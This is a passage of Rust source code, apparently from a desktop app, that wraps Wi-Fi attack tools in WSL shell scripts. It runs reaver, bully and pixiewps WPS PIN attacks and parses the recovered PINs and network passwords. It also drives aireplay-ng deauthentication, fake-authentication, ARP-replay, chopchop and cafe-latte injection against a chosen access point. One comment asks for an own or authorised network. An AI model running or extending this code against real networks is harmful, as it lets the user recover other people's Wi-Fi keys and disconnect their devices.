                pin = Some(v.to_string());
            }
        }
        if let Some(v) = t.split("WPA PSK:").nth(1) {
            let v = v.trim().trim_matches('\'').to_string();
            if !v.is_empty() {
                psk = Some(v);
            }
        }
    }
    (pin, psk)
}

fn win_path_to_wsl(p: &str) -> String {
    let b = p.as_bytes();
    if b.len() >= 3 && b[1] == b':' {
        let drive = (b[0] as char).to_ascii_lowercase();
        let rest = p[2..].replace('\\', "/");
        return format!("/mnt/{drive}{rest}");
    }
    p.replace('\\', "/")
}

/// Fichero de cancelación compartido por reaver/captura/airplay: la UI lo
/// escribe con `linux_cancel` (Detener) y los scripts lo sondean para matar el
/// proceso en curso sin esperar al timeout.
fn linux_cancel_paths() -> (std::path::PathBuf, String) {
    let (_, cancel_file) = crate::usb_raw::wps_temp_paths();
    let wsl = win_path_to_wsl(&cancel_file.to_string_lossy());
    (cancel_file, wsl)
}

/// Detener para el motor Linux: escribe la bandera de cancelación que leen
/// reaver, `linux_capture_pcap` y `linux_airplay`. Best-effort e idempotente.
#[command]
pub fn linux_cancel() -> bool {
    let (cancel_file, _) = linux_cancel_paths();
    std::fs::write(&cancel_file, "1").is_ok()
}

/// Verifica si una herramienta existe dentro del distro WSL (`which <tool>`).
fn which_tool(tool: &str) -> bool {
    let out = crate::process_util::hidden_command("wsl.exe")
        .args(["-d", &distro(), "--", "which", tool])
        .output();
    match out {
        Ok(o) => o.status.success(),
        Err(_) => false,
    }
}

/// Estado de las herramientas WPS dentro del distro WSL (`uifipill-wps`).
#[derive(Serialize, Default)]
pub struct LinuxToolsStatus {
    pub reaver: bool,
    pub bully: bool,
    pub pixiewps: bool,
    pub wash: bool,
    pub airodump_ng: bool,
    pub iw: bool,
    pub message: String,
}

/// Comando de diagnóstico: lista qué herramientas WPS están instaladas en WSL.
#[command]
pub async fn linux_tools_check() -> LinuxToolsStatus {
    let reaver = which_tool("reaver");
    let bully = which_tool("bully");
    let pixiewps = which_tool("pixiewps");
    let wash = which_tool("wash");
    let airodump_ng = which_tool("airodump-ng");
    let iw = which_tool("iw");
    let mut missing: Vec<&str> = Vec::new();
    if !reaver { missing.push("reaver"); }
    if !bully { missing.push("bully"); }
    if !pixiewps { missing.push("pixiewps"); }
    if !wash { missing.push("wash"); }
    if !airodump_ng { missing.push("airodump-ng"); }
    if !iw { missing.push("iw"); }
    let message = if missing.is_empty() {
        "Todas las herramientas WPS están instaladas en WSL.".to_string()
    } else {
        format!("Faltan en WSL: {}. Instálalas o se saltarán automáticamente en los ataques.", missing.join(", "))
    };
    LinuxToolsStatus { reaver, bully, pixiewps, wash, airodump_ng, iw, message }
}

fn reaver_blocking(bssid: String, channel: u8, pin: Option<String>, pixie: bool, seconds: u64) -> LinuxReaverResult {
    if !which_tool("reaver") {
        return LinuxReaverResult {
            message: "❌ reaver no está instalado en WSL (uifipill-wps). Instálalo o se saltará automáticamente.".into(),
            ..Default::default()
        };
    }
    let bssid = bssid.trim().to_lowercase();
    if !valid_mac(&bssid) {
        return LinuxReaverResult { message: "❌ BSSID inválido".into(), ..Default::default() };
    }
    let secs = seconds.clamp(20, 300);
    let pin_arg = match pin.as_deref().map(|s| s.trim()).filter(|s| !s.is_empty()) {
        Some(p) if (7..=8).contains(&p.len()) && p.chars().all(|c| c.is_ascii_digit()) => format!("-p {p} "),
        Some(p) => return LinuxReaverResult { message: format!("❌ PIN inválido: {p}"), ..Default::default() },
        None => String::new(),
    };
    let pixie_arg = if pixie { "-K 1 " } else { "" };
    let ch_arg = if channel == 0 { String::new() } else { format!("-c {channel} ") };
    // Experimento reaver/AIC (cont.296/298/299): fijar el canal con iw antes
    // de lanzar reaver; el fdrv AIC puede no aplicar el canal que reaver pide
    // por ioctl y quedarse en el último canal de scan/wash. Sin verificar al
    // aire todavía (attach en frío -110); en RT73 es inocuo (mismo canal).
    let chan_set = if channel == 0 {
        String::new()
    } else {
        format!("iw dev \"$iface\" set channel {channel} 2>/dev/null; ")
    };
    let busid = match antenna_busid() {
        Ok(b) => b,
        Err(e) => return LinuxReaverResult { message: format!("❌ {e}"), ..Default::default() },
    };
    // Detener (misma bandera que el bucle WPS): el reaver corre en background
    // y se mata si aparece el fichero de cancelación.
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "{}{}{}timeout {secs} reaver -i \"$iface\" -b {bssid} {ch_arg}{pixie_arg}{pin_arg}-vv 2>&1 & rpid=$!; \
         while kill -0 $rpid 2>/dev/null; do \
           if [ -f '{cancel_wsl}' ]; then kill $rpid 2>/dev/null; echo REAVER_CANCELADO; break; fi; \
           sleep 1; \
         done; \
         wait $rpid 2>/dev/null; {}",
        attach_and_iface(&busid),
        SET_MONITOR_MAC,
        chan_set,
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxReaverResult {
                    message: sin_antena_message(&out),
                    output: out.clone(),
                    ..Default::default()
                };
            }
            let cancelled = out.contains("REAVER_CANCELADO");
            let (pin, psk) = parse_reaver_output(&out);
            let success = pin.is_some() || psk.is_some();
            if out.contains("pcap_activate status -5") || out.contains("No such device exists") {
                let iface = out
                    .lines()
                    .find(|l| l.contains("LINUX_IFACE="))
                    .unwrap_or("(sin LINUX_IFACE)");
                return LinuxReaverResult {
                    message: format!(
                        "❌ La antena no expone interfaz para pcap (pcap_activate -5). {iface} \
                         Revisa «Estado motor Linux» y vuelve a adjuntar; si persiste, el driver/firmware \
                         no creó la interfaz en modo monitor."
                    ),
                    ..Default::default()
                };
            }
            let mut message = if let Some(k) = &psk {
                format!("✅ PSK recuperada: {k}{}", pin.as_ref().map(|p| format!(" (PIN {p})")).unwrap_or_default())
            } else if let Some(p) = &pin {
                format!("🔑 PIN recuperado: {p} (sin PSK de red en la salida)")
            } else if cancelled {
                "⏹ reaver cancelado por el usuario (Detener).".into()
            } else {
                format!("⚠️ reaver sin PIN/PSK en {secs}s (ver salida)")
            };
            if !success && channel > 14 {
                message.push_str(" Nota: 5 GHz con AIC no asocia en este build (TX de assoc); wash/clientes 5 GHz sí funcionan. Para reaver 2,4 usa RT73.");
            }
            LinuxReaverResult { success, pin, psk, message, output: out }
        }
        Err(e) => LinuxReaverResult { message: e, ..Default::default() },
    }
}

/// 1.0.148: ejecuta reaver con una antena concreta sin cambiar el selector
/// global de la UI. Usado por el ruteo WPS cuando el AIC no es vendor/WinUSB.
pub async fn linux_reaver_antenna(
    bssid: String,
    channel: u8,
    antenna_id: String,
    pin: Option<String>,
    pixie: bool,
    seconds: u64,
) -> LinuxReaverResult {
    let prev = LINUX_ANTENNA.lock().ok().and_then(|g| g.clone());
    if let Err(e) = linux_set_antenna(antenna_id) {
        return LinuxReaverResult { message: format!("❌ {e}"), ..Default::default() };
    }
    let r = linux_reaver(bssid, channel, pin, Some(pixie), Some(seconds)).await;
    if let Ok(mut g) = LINUX_ANTENNA.lock() {
        *g = prev;
    }
    r
}

/// 1.0.148: 2,4 GHz usa RT73 (el AIC 2,4 canal está limitado en este build
/// WSL); 5 GHz usa AIC. Evita que Auto/reaver use AIC en 2,4 por defecto.
fn choose_reaver_antenna(channel: u8) -> &'static str {
    if channel <= 14 { "148f:2573" } else { "a69c:8d83" }
}

/// 1.0.148: como `linux_reaver` pero eligiendo RT73 en 2,4 y AIC en 5 GHz.
#[command]
pub async fn linux_reaver_auto(
    bssid: String,
    channel: u8,
    pin: Option<String>,
    pixie: Option<bool>,
    seconds: Option<u64>,
) -> LinuxReaverResult {
    let antenna = choose_reaver_antenna(channel);
    linux_reaver_antenna(
        bssid,
        channel,
        antenna.to_string(),
        pin,
        pixie.unwrap_or(true),
        seconds.unwrap_or(45),
    )
    .await
}

/// Ataque WPS con reaver en Linux (acotado por `seconds`, 20-300 s). Requiere
/// red propia/autorizada: los intentos PIN pueden activar el bloqueo del AP.
#[command]
pub async fn linux_reaver(
    bssid: String,
    channel: u8,
    pin: Option<String>,
    pixie: Option<bool>,
    seconds: Option<u64>,
) -> LinuxReaverResult {
    let pixie = pixie.unwrap_or(true);
    let secs = seconds.unwrap_or(45);
    tauri::async_runtime::spawn_blocking(move || reaver_blocking(bssid, channel, pin, pixie, secs))
        .await
        .unwrap_or_else(|_| LinuxReaverResult { message: "join error".into(), ..Default::default() })
}


#[derive(Serialize, Default)]
pub struct LinuxBullyResult {
    pub success: bool,
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub message: String,
    pub output: String,
}

/// Extrae PIN/PSK de la salida de bully (líneas `Pin is '...'` / `Key is '...'`).
fn parse_bully_output(text: &str) -> (Option<String>, Option<String>) {
    let mut pin = None;
    let mut psk = None;
    for line in text.lines() {
        let t = line.trim();
        if let Some(v) = t.split("Pin is").nth(1) {
            let v = v.trim().trim_matches('\'').split_whitespace().next().unwrap_or("").trim_matches('\'');
            if v.len() >= 7 && v.chars().all(|c| c.is_ascii_digit()) {
                pin = Some(v.to_string());
            }
        }
        if let Some(v) = t.split("Key is").nth(1) {
            let v = v.trim().trim_matches('\'').to_string();
            if !v.is_empty() {
                psk = Some(v);
            }
        }
    }
    (pin, psk)
}

fn bully_blocking(bssid: String, channel: u8, pin: Option<String>, _pixie: bool, seconds: u64) -> LinuxBullyResult {
    if !which_tool("bully") {
        return LinuxBullyResult {
            message: "❌ bully no está instalado en WSL (uifipill-wps). Instálalo o se saltará automáticamente.".into(),
            ..Default::default()
        };
    }
    let bssid = bssid.trim().to_lowercase();
    if !valid_mac(&bssid) {
        return LinuxBullyResult { message: "❌ BSSID inválido".into(), ..Default::default() };
    }
    let secs = seconds.clamp(20, 300);
    let pin_arg = match pin.as_deref().map(|s| s.trim()).filter(|s| !s.is_empty()) {
        Some(p) if (7..=8).contains(&p.len()) && p.chars().all(|c| c.is_ascii_digit()) => format!("-p {p} "),
        Some(p) => return LinuxBullyResult { message: format!("❌ PIN inválido: {p}"), ..Default::default() },
        None => String::new(),
    };
    // bully no tiene un flag "-K 1" equivalente a reaver; el parámetro `pixie`
    // se acepta por consistencia de API, pero bully ejecuta su ataque WPS online.
    let ch_arg = if channel == 0 { String::new() } else { format!("-c {channel} ") };
    let chan_set = if channel == 0 {
        String::new()
    } else {
        format!("iw dev \"$iface\" set channel {channel} 2>/dev/null; ")
    };
    let busid = match antenna_busid() {
        Ok(b) => b,
        Err(e) => return LinuxBullyResult { message: format!("❌ {e}"), ..Default::default() },
    };
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "{}{}{}timeout {secs} bully -i \"$iface\" -b {bssid} {ch_arg}{pin_arg}-vvv 2>&1 & bpid=$!; \
         while kill -0 $bpid 2>/dev/null; do \
           if [ -f '{cancel_wsl}' ]; then kill $bpid 2>/dev/null; echo BULLY_CANCELADO; break; fi; \
           sleep 1; \
         done; \
         wait $bpid 2>/dev/null; {}",
        attach_and_iface(&busid),
        SET_MONITOR_MAC,
        chan_set,
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxBullyResult {
                    message: sin_antena_message(&out),
                    output: out.clone(),
                    ..Default::default()
                };
            }
            let cancelled = out.contains("BULLY_CANCELADO");
            let (pin, psk) = parse_bully_output(&out);
            let success = pin.is_some() || psk.is_some();
            if out.contains("pcap_activate status -5") || out.contains("No such device exists") {
                let iface = out
                    .lines()
                    .find(|l| l.contains("LINUX_IFACE="))
                    .unwrap_or("(sin LINUX_IFACE)");
                return LinuxBullyResult {
                    message: format!(
                        "❌ La antena no expone interfaz para pcap (pcap_activate -5). {iface} \
                         Revisa «Estado motor Linux» y vuelve a adjuntar; si persiste, el driver/firmware \
                         no creó la interfaz en modo monitor."
                    ),
                    ..Default::default()
                };
            }
            let mut message = if let Some(k) = &psk {
                format!("✅ Clave recuperada: {k}{}", pin.as_ref().map(|p| format!(" (PIN {p})")).unwrap_or_default())
            } else if let Some(p) = &pin {
                format!("🔑 PIN recuperado: {p} (sin clave de red en la salida)")
            } else if cancelled {
                "⏹ bully cancelado por el usuario (Detener).".into()
            } else {
                format!("⚠️ bully sin PIN/clave en {secs}s (ver salida)")
            };
            if !success && channel > 14 {
                message.push_str(" Nota: 5 GHz con AIC no asocia en este build (TX de assoc). Para bully 2,4 usa RT73.");
            }
            LinuxBullyResult { success, pin, psk, message, output: out }
        }
        Err(e) => LinuxBullyResult { message: e, ..Default::default() },
    }
}

/// 1.0.154: ejecuta bully con una antena concreta sin cambiar el selector global.
pub fn linux_bully_antenna(
    bssid: String,
    channel: u8,
    antenna_id: String,
    pin: Option<String>,
    pixie: bool,
    seconds: u64,
) -> LinuxBullyResult {
    let prev = LINUX_ANTENNA.lock().ok().and_then(|g| g.clone());
    if let Err(e) = linux_set_antenna(antenna_id) {
        return LinuxBullyResult { message: format!("❌ {e}"), ..Default::default() };
    }
    let r = bully_blocking(bssid, channel, pin, pixie, seconds);
    if let Ok(mut g) = LINUX_ANTENNA.lock() {
        *g = prev;
    }
    r
}

/// 1.0.154: 2,4 GHz usa RT73; 5 GHz usa AIC.
fn choose_bully_antenna(channel: u8) -> &'static str {
    if channel <= 14 { "148f:2573" } else { "a69c:8d83" }
}

/// Ataque WPS con bully en Linux (acotado por `seconds`, 20-300 s).
#[command]
pub async fn linux_bully_auto(
    bssid: String,
    channel: u8,
    pin: Option<String>,
    pixie: Option<bool>,
    seconds: Option<u64>,
) -> LinuxBullyResult {
    let antenna = choose_bully_antenna(channel);
    linux_bully_antenna(
        bssid,
        channel,
        antenna.to_string(),
        pin,
        pixie.unwrap_or(false),
        seconds.unwrap_or(45),
    )
}

/// Ataque WPS con bully en Linux (acotado por `seconds`, 20-300 s).
#[command]
pub async fn linux_bully(
    bssid: String,
    channel: u8,
    pin: Option<String>,
    pixie: Option<bool>,
    seconds: Option<u64>,
) -> LinuxBullyResult {
    let pixie = pixie.unwrap_or(false);
    let secs = seconds.unwrap_or(45);
    tauri::async_runtime::spawn_blocking(move || bully_blocking(bssid, channel, pin, pixie, secs))
        .await
        .unwrap_or_else(|_| LinuxBullyResult { message: "join error".into(), ..Default::default() })
}



#[derive(Serialize, Default)]
pub struct LinuxPixieResult {
    pub success: bool,
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub message: String,
    pub output: String,
}

/// Extrae el PIN de la salida de pixiewps (líneas `[+] PIN found: 12345670` / `WPS PIN: 12345670`).
fn parse_pixiewps_output(text: &str) -> Option<String> {
    for line in text.lines() {
        let t = line.trim();
        for token in ["PIN found", "WPS PIN:"] {
            if let Some(rest) = t.split(token).nth(1) {
                let v = rest
                    .split_whitespace()
                    .next()
                    .unwrap_or("")
                    .trim_matches(':')
                    .trim_matches('\'')
                    .trim();
                if v.len() >= 7 && v.chars().all(|c| c.is_ascii_digit()) {
                    return Some(v.to_string());
                }
            }
        }
    }
    None
}

/// Ataque WPS Pixie offline con pixiewps en Linux.
///
/// pixiewps es puramente offline: no necesita interfaz WiFi ni canal, solo los
/// valores capturados de un intercambio WPS (PKE, PKR, E-Hash1, E-Hash2,
/// AuthKey y opcionalmente E-Nonce). Los campos `bssid`/`channel` se aceptan
/// por consistencia con el resto de herramientas WPS y se informan en el
/// mensaje, pero no se pasan al binario.
#[allow(clippy::too_many_arguments)]
/// Justificación: mapea 1:1 a los parámetros de pixiewps (PKE/PKR/E-Hash1/2/AuthKey/E-Nonce)
/// más objetivo y timeout; un struct no aportaría claridad y complicaría la firma desde Tauri.
fn pixiewps_blocking(
    bssid: Option<String>,
    channel: Option<u8>,
    pke: Option<String>,
    pkr: Option<String>,
    ehash1: Option<String>,
    ehash2: Option<String>,
    authkey: Option<String>,
    e_nonce: Option<String>,
    seconds: u64,
) -> LinuxPixieResult {
    if !which_tool("pixiewps") {
        return LinuxPixieResult {
            message: "❌ pixiewps no está instalado en WSL (uifipill-wps). Instálalo o se saltará automáticamente.".into(),
            ..Default::default()
        };
    }
    let secs = seconds.clamp(20, 300);
    let target = bssid.as_deref().unwrap_or("(sin objetivo)");
    let ch = channel.map(|c| c.to_string()).unwrap_or_else(|| "auto".to_string());

    // Parámetros obligatorios de pixiewps.
    let missing: Vec<&str> = [
        ("PKE", pke.as_deref()),
        ("PKR", pkr.as_deref()),
        ("E-Hash1", ehash1.as_deref()),
        ("E-Hash2", ehash2.as_deref()),
        ("AuthKey", authkey.as_deref()),
    ]
    .into_iter()
    .filter_map(|(name, v)| v.is_none().then_some(name))
    .collect();
    if !missing.is_empty() {
        return LinuxPixieResult {
            success: false,
            message: format!(
                "❌ pixiewps necesita los valores capturados del intercambio WPS (faltan: {}) \
                 Captura primero M2/M4 con reaver/bully o con captura pasiva, luego pasa pke/pkr/ehash1/ehash2/authkey.",
                missing.join(", ")
            ),
            ..Default::default()
        };
    }

    let mut args: Vec<String> = Vec::new();
    args.push(format!("-e {}", pke.as_deref().unwrap()));
    args.push(format!("-r {}", pkr.as_deref().unwrap()));
    args.push(format!("-s {}", ehash1.as_deref().unwrap()));
    args.push(format!("-z {}", ehash2.as_deref().unwrap()));
    args.push(format!("-a {}", authkey.as_deref().unwrap()));
    if let Some(n) = e_nonce.as_deref().filter(|s| !s.is_empty()) {
        args.push(format!("-n {n}"));
    }

    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let args_joined = args.join(" ");
    let script = format!(
        "timeout {secs} pixiewps {args_joined} 2>&1 & ppid=$!; \
         while kill -0 $ppid 2>/dev/null; do \
           if [ -f '{cancel_wsl}' ]; then kill $ppid 2>/dev/null; echo PIXIEWPS_CANCELADO; break; fi; \
           sleep 1; \
         done; \
         wait $ppid 2>/dev/null; {}",
        detach_script("")
    );

    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxPixieResult {
                    message: sin_antena_message(&out),
                    output: out.clone(),
                    ..Default::default()
                };
            }
            let cancelled = out.contains("PIXIEWPS_CANCELADO");
            let pin = parse_pixiewps_output(&out);
            let success = pin.is_some();
            if out.contains("not found") || out.contains("PIN not found") {
                return LinuxPixieResult {
                    success: false,
                    message: format!("❌ pixiewps no pudo recuperar el PIN contra {target} CH{ch} (ver salida)"),
                    output: out,
                    ..Default::default()
                };
            }
            let message = if let Some(p) = &pin {
                format!("🔑 PIN recuperado por pixiewps: {p} contra {target} CH{ch}")
            } else if cancelled {
                "⏹ pixiewps cancelado por el usuario (Detener).".into()
            } else {
                format!("⚠️ pixiewps sin PIN en {secs}s contra {target} CH{ch} (ver salida)")
            };
            LinuxPixieResult { success, pin, psk: None, message, output: out }
        }
        Err(e) => LinuxPixieResult { message: e, ..Default::default() },
    }
}

/// 1.0.155: ataque WPS Pixie offline con pixiewps en Linux (acotado por `seconds`, 20-300 s).
#[allow(clippy::too_many_arguments)]
/// Justificación: idéntica a `pixiewps_blocking`; expone los parámetros de pixiewps 1:1 desde Tauri.
#[command]
pub async fn linux_pixiewps_auto(
    bssid: Option<String>,
    channel: Option<u8>,
    pke: Option<String>,
    pkr: Option<String>,
    ehash1: Option<String>,
    ehash2: Option<String>,
    authkey: Option<String>,
    e_nonce: Option<String>,
    seconds: Option<u64>,
) -> LinuxPixieResult {
    pixiewps_blocking(bssid, channel, pke, pkr, ehash1, ehash2, authkey, e_nonce, seconds.unwrap_or(45))
}

/// 1.0.155: ataque WPS Pixie offline con pixiewps en Linux (acotado por `seconds`, 20-300 s).
#[allow(clippy::too_many_arguments)]
/// Justificación: idéntica a `pixiewps_blocking`; expone los parámetros de pixiewps 1:1 desde Tauri.
#[command]
pub async fn linux_pixiewps(
    bssid: Option<String>,
    channel: Option<u8>,
    pke: Option<String>,
    pkr: Option<String>,
    ehash1: Option<String>,
    ehash2: Option<String>,
    authkey: Option<String>,
    e_nonce: Option<String>,
    seconds: Option<u64>,
) -> LinuxPixieResult {
    pixiewps_blocking(bssid, channel, pke, pkr, ehash1, ehash2, authkey, e_nonce, seconds.unwrap_or(45))
}



#[derive(Serialize, Default)]
pub struct LinuxCaptureResult {
    pub success: bool,
    pub message: String,
    pub pcap_path: String,
    pub output: String,
}

fn valid_channel(ch: u8) -> bool {
    (1..=14).contains(&ch) || (32..=177).contains(&ch)
}

fn linux_rf_status_blocking() -> LinuxResult {
    let busid = match antenna_busid() {
        Ok(b) => b,
        Err(e) => return LinuxResult::fail(format!("❌ {e}")),
    };
    let script = format!(
        "{}iw dev \"$iface\" info 2>&1; echo '---'; iwconfig \"$iface\" 2>/dev/null | head -5; {}",
        attach_and_iface(&busid),
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxResult::fail(sin_antena_message(&out));
            }
            LinuxResult { success: true, message: "Estado RF Linux leído.".into(), output: out, ..Default::default() }
        }
        Err(e) => LinuxResult::fail(e),
    }
}

#[command]
pub async fn linux_rf_status() -> LinuxResult {
    tauri::async_runtime::spawn_blocking(linux_rf_status_blocking)
        .await
        .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

fn linux_set_channel_blocking(channel: u8) -> LinuxResult {
    if !valid_channel(channel) {
        return LinuxResult::fail(format!("❌ Canal inválido: {channel}"));
    }
    let busid = match antenna_busid() {
        Ok(b) => b,
        Err(e) => return LinuxResult::fail(format!("❌ {e}")),
    };
    let script = format!(
        "{}{}iw dev \"$iface\" set channel {channel} 2>&1; echo CHAN=$?; iw dev \"$iface\" info 2>&1 | grep channel; {}",
        attach_and_iface(&busid),
        SET_MONITOR,
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxResult::fail(sin_antena_message(&out));
            }
            let ok = out.contains("CHAN=0");
            LinuxResult {
                success: ok,
                message: if ok { format!("Canal {channel} fijado (Linux).") } else { format!("No se pudo fijar canal {channel}.") },
                output: out,
                ..Default::default()
            }
        }
        Err(e) => LinuxResult::fail(e),
    }
}

#[command]
pub async fn linux_set_channel(channel: u8) -> LinuxResult {
    tauri::async_runtime::spawn_blocking(move || linux_set_channel_blocking(channel))
        .await
        .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

fn airplay_blocking(
    mode: String,
    bssid: Option<String>,
    client: Option<String>,
    count: Option<u16>,
    source_mac: Option<String>,
    channel: Option<u8>,
) -> LinuxResult {
    let mode = mode.trim().to_lowercase();
    let bssid = bssid.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());
    let client = client.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());
    let source_mac = source_mac.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());
    let channel = channel.filter(|c| valid_channel(*c));

    macro_rules! req {
      ($opt:expr, $msg:literal) => {
        match $opt {
          Some(v) => v,
          None => return LinuxResult::fail($msg.into()),
        }
      };
    }

    let (aireplay_mode, bssid_arg, client_arg, source_arg, count) = match mode.as_str() {
        "deauth" => {
            let b = req!(bssid.as_deref(), "❌ deauth: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let c = client.as_deref();
            if let Some(x) = c { if !valid_mac(x) { return LinuxResult::fail(format!("❌ MAC cliente inválida: {x}")); } }
            ( "--deauth".to_string(), format!("-a {b} "), c.map(|x| format!("-c {x} ")).unwrap_or_default(),
              String::new(), count.unwrap_or(10).clamp(1, 200).to_string() )
        }
        "disassoc" => {
            let b = req!(bssid.as_deref(), "❌ disassoc: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let c = client.as_deref();
            if let Some(x) = c { if !valid_mac(x) { return LinuxResult::fail(format!("❌ MAC cliente inválida: {x}")); } }
            ( "--disassoc".to_string(), format!("-a {b} "), c.map(|x| format!("-c {x} ")).unwrap_or_default(),
              String::new(), count.unwrap_or(5).clamp(1, 200).to_string() )
        }
        "fakeauth" => {
            let b = req!(bssid.as_deref(), "❌ fakeauth: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let s = req!(source_mac.as_deref(), "❌ fakeauth: falta MAC origen");
            if !valid_mac(s) { return LinuxResult::fail(format!("❌ MAC origen inválida: {s}")); }
            ( "--fakeauth".to_string(), format!("-a {b} "), String::new(), format!("-h {s} "), count.unwrap_or(1).clamp(1, 200).to_string() )
        }
        "arp_replay" | "arpreplay" => {
            let b = req!(bssid.as_deref(), "❌ arp_replay: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let s = source_mac.as_deref();
            if let Some(x) = s { if !valid_mac(x) { return LinuxResult::fail(format!("❌ MAC origen inválida: {x}")); } }
            ( "--arpreplay".to_string(), format!("-a {b} "), String::new(), s.map(|x| format!("-h {x} ")).unwrap_or_default(), String::new() )
        }
        "chopchop" => {
            let b = req!(bssid.as_deref(), "❌ chopchop: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let s = req!(source_mac.as_deref(), "❌ chopchop: falta MAC origen");
            if !valid_mac(s) { return LinuxResult::fail(format!("❌ MAC origen inválida: {s}")); }
            ( "--chopchop".to_string(), format!("-a {b} "), String::new(), format!("-h {s} "), String::new() )
        }
        "fragment" => {
            let b = req!(bssid.as_deref(), "❌ fragment: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let s = source_mac.as_deref();
            if let Some(x) = s { if !valid_mac(x) { return LinuxResult::fail(format!("❌ MAC origen inválida: {x}")); } }
            ( "--fragment".to_string(), format!("-a {b} "), String::new(), s.map(|x| format!("-h {x} ")).unwrap_or_default(), String::new() )
        }
        "cafe-latte" | "cafe_latte" => {
            let b = req!(bssid.as_deref(), "❌ cafe-latte: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let c = req!(client.as_deref(), "❌ cafe-latte: falta MAC cliente");
            if !valid_mac(c) { return LinuxResult::fail(format!("❌ MAC cliente inválida: {c}")); }
            ( "--cafe-latte".to_string(), format!("-a {b} "), String::new(), format!("-h {c} "), String::new() )
        }
        "injection_test" => ( "--test".to_string(), String::new(), String::new(), String::new(), String::new() ),
        "interactive" => return LinuxResult::fail("❌ Inyección interactiva no está soportada por el motor Linux (requiere consola/TTY).".into()),
        other => return LinuxResult::fail(format!("❌ Modo de aireplay no reconocido: {other}")),
    };

    let busid = match antenna_busid() {
        Ok(b) => b,
        Err(e) => return LinuxResult::fail(format!("❌ {e}")),
    };
    let channel_cmd = match channel {
        Some(ch) => format!("iw dev \"$iface\" set channel {ch} 2>/dev/null; "),
        None => String::new(),
    };
    // Detener (fichero de cancelación compartido) y tope de 120 s: algunos
    // modos de aireplay-ng (--arpreplay, --test, ...) no terminan solos.
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "{}{}{}aireplay-ng {aireplay_mode} {count} {bssid_arg}{client_arg}{source_arg}\"$iface\" 2>&1 & apid=$!; \
         n=0; \
         while kill -0 $apid 2>/dev/null; do \
           if [ -f '{cancel_wsl}' ]; then kill $apid 2>/dev/null; echo AIRPLAY_CANCELADO; break; fi; \
           if [ $n -ge 120 ]; then kill $apid 2>/dev/null; echo AIRPLAY_TIMEOUT; break; fi; \
           sleep 1; n=$((n+1)); \
         done; \
         wait $apid 2>/dev/null; echo EXIT=$?; {}",
        attach_and_iface(&busid),
        SET_MONITOR,
        channel_cmd,
        detach_script(&busid),
        aireplay_mode = aireplay_mode,
        bssid_arg = bssid_arg,
        client_arg = client_arg,
        source_arg = source_arg,
    );

    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxResult::fail(sin_antena_message(&out));
            }
            let cancelled = out.contains("AIRPLAY_CANCELADO");
            let timedout = out.contains("AIRPLAY_TIMEOUT");
            let bad = ["Invalid", "usage:", "not found", "No such device", "pcap_activate status"];
            let ok = !cancelled
                && !bad.iter().any(|b| out.to_lowercase().contains(&b.to_lowercase()))
                && (out.contains("EXIT=0") || out.contains("Injection is working")
                    || out.contains("Association successful") || out.contains("Sent "));
            let message = if ok {
                format!("aireplay-ng {mode} OK contra {}{}", bssid.as_deref().unwrap_or("(sin objetivo)"),
                    if channel.is_some() { format!(" CH{channel:?}") } else { String::new() })
            } else if cancelled {
                format!("aireplay-ng {mode} cancelado por el usuario (Detener).")
            } else if timedout {
                format!("aireplay-ng {mode} cortado a los 120 s sin confirmación clara.")
            } else {
                format!("aireplay-ng {mode} sin confirmación clara.")
            };
            LinuxResult { success: ok, message, output: out, ..Default::default() }
        }
        Err(e) => LinuxResult::fail(e),
    }
}

#[command]
pub async fn linux_airplay(
    mode: String,
    bssid: Option<String>,
    client: Option<String>,
    count: Option<u16>,
    source_mac: Option<String>,
    channel: Option<u8>,
) -> LinuxResult {
    tauri::async_runtime::spawn_blocking(move || {
        airplay_blocking(mode, bssid, client, count, source_mac, channel)
    })
    .await
    .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

fn capture_pcap_blocking(
    bssid: String,
    channel: u8,
    seconds: u64,
    deauth_count: u16,
    client: Option<String>,
) -> LinuxCaptureResult {
    let bssid = bssid.trim().to_lowercase();
    if !valid_mac(&bssid) {
        return LinuxCaptureResult { message: "❌ BSSID inválido".into(), ..Default::default() };
    }
    if !valid_channel(channel) {
        return LinuxCaptureResult { message: format!("❌ Canal inválido: {channel}"), ..Default::default() };
    }
    let secs = seconds.clamp(10, 300);
    let deauth_count = deauth_count.min(200);
    let client_arg = match client.as_deref().map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty()) {
        Some(c) if valid_mac(&c) => format!("-c {c} "),
